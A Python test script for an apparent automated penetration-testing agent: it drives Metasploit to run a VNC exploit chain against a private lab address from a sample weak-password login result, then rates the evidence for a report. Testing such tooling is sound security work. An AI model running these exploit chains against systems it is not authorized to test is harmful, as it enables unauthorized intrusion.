#!/usr/bin/env python3
"""Test VNC exploit chain with fallback verification"""

import sys
sys.path.insert(0, '.')
from apfa_agent.msf_wrapper import MetasploitWrapper

def main():
    print('Connecting to Metasploit...')
    msf = MetasploitWrapper()

    if msf.client:
        print('Connected!')
        
        # Test VNC chain - correct argument order
        print('\n=== Testing VNC Exploit Chain ===')
        result = msf.run_exploit_chain(
            scanner_module='auxiliary/scanner/vnc/vnc_login',
            scanner_output='[+] 192.168.126.128:5900 - Login Successful: :password',
            target_ip='192.168.126.128',
            port=5900
        )
        
        print(f'\nResult:')
        print(f'  Success: {result.get("success")}')
        print(f'  Session Type: {result.get("session_type")}')
        print(f'  Chained From: {result.get("chained_from")}')
        output = result.get("output", "")
        print(f'  Output:\n{output[:800]}')
        
        # Test evidence classification
        print('\n=== Testing Evidence Classification ===')
        from apfa_agent.report_generator import ReportGenerator
        rg = ReportGenerator()
        
        # Test the evidence rating - needs to be wrapped in 'details' key
        evidence = rg.rate_evidence_quality({
            'details': {
                'session_type': 'vnc_authenticated',
                'output': result.get('output', '')
            }
        })
        print(f'  Level: {evidence["level"]}')
        print(f'  Score: {evidence["score"]}')
        print(f'  Reason: {evidence["reason"]}')
        print(f'  Icon: {evidence["icon"]}')
    else:
        print('Failed to connect to MSF')

if __name__ == '__main__':
    main()
